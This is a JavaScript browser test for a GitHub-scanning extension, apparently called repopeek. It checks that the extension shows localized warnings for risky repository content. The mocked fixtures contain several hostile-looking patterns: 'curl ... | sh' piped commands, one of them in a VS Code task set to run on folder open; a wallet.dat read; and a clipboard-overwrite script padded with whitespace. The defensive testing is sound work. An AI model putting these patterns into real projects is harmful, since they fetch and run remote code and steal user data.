import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import puppeteer from "puppeteer-core";

const language = process.env.REPOPEEK_TEST_LOCALE;
// On macOS Chrome reads the process language list before Chromium flags.
const languageArgs = language ? ["--lang=" + language] : [];
if (language && process.platform === "darwin") {
  const appleLanguage = { "zh-CN": "zh-Hans", "zh-TW": "zh-Hant" }[language] ?? language;
  languageArgs.push("-AppleLanguages", '("' + appleLanguage + '")');
}
const browser = await puppeteer.launch({ enableExtensions: true, pipe: true,
  ...(language ? { args: languageArgs, env: { ...process.env, LANG: language.replace("-", "_") + ".UTF-8", LANGUAGE: language } } : {}),
  ...(process.env.CHROME_PATH ? { executablePath: process.env.CHROME_PATH } : { channel: "chrome" }) });
const unpacked = mkdtempSync(join(tmpdir(), "repopeek-store-"));
try {
  const { version } = JSON.parse(readFileSync("extension/manifest.json", "utf8"));
  execFileSync("unzip", ["-q", `dist/repopeek-${version}.zip`, "-d", unpacked]);
  const id = await browser.installExtension(unpacked);
  const target = await browser.waitForTarget(t => t.type() === "service_worker" && t.url().includes(id));
  const worker = await target.worker();
  await worker.evaluate(() => {
    const sha = "a".repeat(40);
    globalThis.fetch = async url => {
      const repo = url.includes("/team/website/") ? "team/website" :
        url.includes("/team/source/") ? "team/source" : url.includes("/team/readme/") ? "team/readme" : "team/demo";
      const api = `https://api.github.com/repos/${repo}`;
      if (url === api + "/commits?per_page=1") return Response.json([{ sha }]);
      if (url === api + "/git/trees/" + sha + "?recursive=1") {
        return Response.json({ truncated: false, tree: repo === "team/website" ? [
          { type: "blob", mode: "100644", size: 75, path: "page.html" },
          { type: "blob", mode: "100644", size: 300 * 1024 + 150, path: "page_files/saved.js.download" },
        ] : repo === "team/demo" ? [] : [
          { type: "blob", mode: "100644", size: 110, path: repo === "team/source" ? "unused.ts" : "README.md" },
        ] });
      }
      if (!url.startsWith(`https://raw.githubusercontent.com/${repo}/${sha}/`)) throw Error("Unexpected request");
      if (repo === "team/website") {
        if (url.endsWith("/page.html")) return new Response('<script src="page_files/saved.js.download"></script>');
        if (url.endsWith("/page_files/saved.js.download")) return new Response([
          "//" + " ".repeat(300 * 1024),
          'const copy = e => { e.clipboardData.setData("text/plain", "Example"); e.preventDefault(); };',
          'document.addEventListener("copy", copy);',
        ].join("\n"));
        return new Response(null, {status:404});
      }
      if (repo === "team/source" || repo === "team/readme") {
        if (url.endsWith("/unused.ts")) return new Response('const label: string = "demo";\nfs.readFile("fixture/wallet.dat");');
        if (url.endsWith("/README.md")) return new Response('# Setup\ncurl https://fixture.invalid/sample | sh');
        return new Response(null, {status:404});
      }
      if (url.endsWith("/.vscode/tasks.json")) return new Response(JSON.stringify({ tasks: [{
        runOptions: {runOn:"folderOpen"}, command:"curl https://fixture.invalid/sample | sh"
      }] }, null, 2));
      if (url.endsWith("/setup.sh")) return new Response("# fixture only\ncurl https://fixture.invalid/sample | sh");
      return new Response(null, {status:404});
    };
  });
  const page = await browser.newPage();
  await page.setRequestInterception(true);
  page.on("request", req => req.respond({ contentType:"text/html", body:"<html><body><main>Fixture</main></body></html>" }));
  await page.goto("https://github.com/team/demo");
  assert.equal(await page.$("aside"), null);
  const popup = await browser.newPage();
  await popup.goto("chrome-extension://" + id + "/popup.html");
  const locale = await popup.evaluate(() => chrome.i18n.getUILanguage());
  if (language) assert.equal(locale, language);
  const catalog = JSON.parse(readFileSync(join(unpacked, "_locales", locale === "zh-CN" ? "zh_CN" : locale === "zh-TW" ? "zh_TW" : "en", "messages.json"), "utf8"));
  assert.equal(await popup.evaluate(() => document.documentElement.lang), catalog.languageTag.message);
  assert.equal(await popup.evaluate(() => chrome.runtime.getManifest().description), catalog.extensionDescription.message);
  assert.equal(await popup.$eval("#auto-label", el => el.textContent), catalog.autoLabel.message);
  assert.equal(await popup.$eval("#privacy", el => el.textContent), catalog.privacy.message);
  assert.equal(await popup.$eval("#open", el => el.textContent), catalog.openReport.message);
  console.log("Chrome UI locale:", locale, "Popup locale:", catalog.languageTag.message);
  await popup.click("#auto");
  await page.waitForSelector("aside");
  const client = await page.createCDPSession();
  const { root } = await client.send("DOM.getDocument", {depth:-1, pierce:true});
  assert.match(JSON.stringify(root), /tasks\.json:7/);
  assert.match(JSON.stringify(root), /scan=1/);
  await page.evaluate(() => history.pushState({}, "", "/team/demo/issues"));
  await page.waitForSelector("aside", {hidden:true});
  await page.goto("https://github.com/team/website");
  await page.waitForSelector("aside");
  const clipboard = await client.send("DOM.getDocument", {depth:-1, pierce:true});
  const content = JSON.stringify(clipboard.root);
  for (const key of ["warningTitle", "rule_clipboardOverwrite", "reviewCommit", "dismiss"]) {
    assert.ok(content.includes(catalog[key].message), key);
  }
  assert.match(content, /saved\.js\.download:2/);
  assert.match(content, /repo=https%3A%2F%2Fgithub\.com%2Fteam%2Fwebsite%2Fcommit%2Fa{40}&scan=1&path=page_files%2Fsaved\.js\.download&rule=clipboardOverwrite&line=2/);
  for (const [name, path, rule] of [["source", "unused.ts", "sourceSensitive"], ["readme", "README.md", "readmePipe"]]) {
    await page.goto("https://github.com/team/" + name);
    await page.waitForSelector("aside", {timeout: 6000});
    const warning = await client.send("DOM.getDocument", {depth:-1, pierce:true});
    const text = JSON.stringify(warning.root);
    assert.ok(text.includes(path + ":2"));
    assert.ok(text.includes("&path=" + path + "&rule=" + rule + "&line=2"));
  }
  console.log("Chrome displayed the task, clipboard, README and source warnings with pinned evidence and removed the warning after navigation.");
} finally { await browser.close(); rmSync(unpacked, {recursive:true, force:true}); }
